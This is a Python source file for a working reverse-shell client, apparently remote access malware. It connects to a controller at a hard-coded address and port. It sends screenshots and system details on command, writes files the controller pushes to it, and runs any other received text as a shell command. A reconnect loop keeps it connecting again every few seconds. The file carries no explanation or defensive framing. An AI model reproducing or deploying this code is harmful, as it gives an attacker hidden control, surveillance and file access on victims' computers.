import socket
import subprocess
import io
import pyautogui
import time
import platform
from datetime import datetime
import json

def safe_get(func, default="Unavailable"):
    try:
        return func()
    except Exception:
        return default
    
def main():
    ip = "127.0.0.1"
    port = 4444
    server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    server.connect((ip, port))

    while True:
        command = server.recv(2048)
        if not command:
            break
        cmd = command.decode()
        print(cmd)
        if cmd == "SCSHOT":
            screenshot = pyautogui.screenshot()
            buffer = io.BytesIO()
            screenshot.save(buffer, format="PNG")
            buffer.seek(0)
            server.send("screenshot".encode())
            data = buffer.getvalue()
            server.send(len(data).to_bytes(8, 'big'))
            server.sendall(data)
        
        elif cmd == "infosystem":
            info = {}
            info['datetime'] = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
            info["OS"] = safe_get(platform.system)
            info["OS_version"] = safe_get(platform.version)
            for key, value in info.items():
                print(f'{key} : {value}')
            data = json.dumps(info).encode()
            server.send("info".encode())
            server.send(len(data).to_bytes(8, 'big'))
            server.sendall(data)
        
        elif cmd == "uploadfile":
            filename = server.recv(1024)
            size = server.recv(1024).decode()
            try:
                with open(filename, "wb") as f:
                    received = 0
                    while received < int(size):
                        chunk = server.recv(1024)
                        if not chunk:
                            break
                        f.write(chunk)
                        received += len(chunk)
                        f.flush()
                server.send(b"RECEIVED")
            except Exception as e:
                server.send(f"ERROR: {e}".encode())
        else: 
            result = subprocess.run(cmd, shell=True, capture_output=True, text=True)
            output = result.stdout + result.stderr 
            if not output:
                output = "No output.\n"

            server.sendall(output.encode())

    server.close()

if __name__ == "__main__":
    while True:
        try:
            main()
        except:
            time.sleep(5)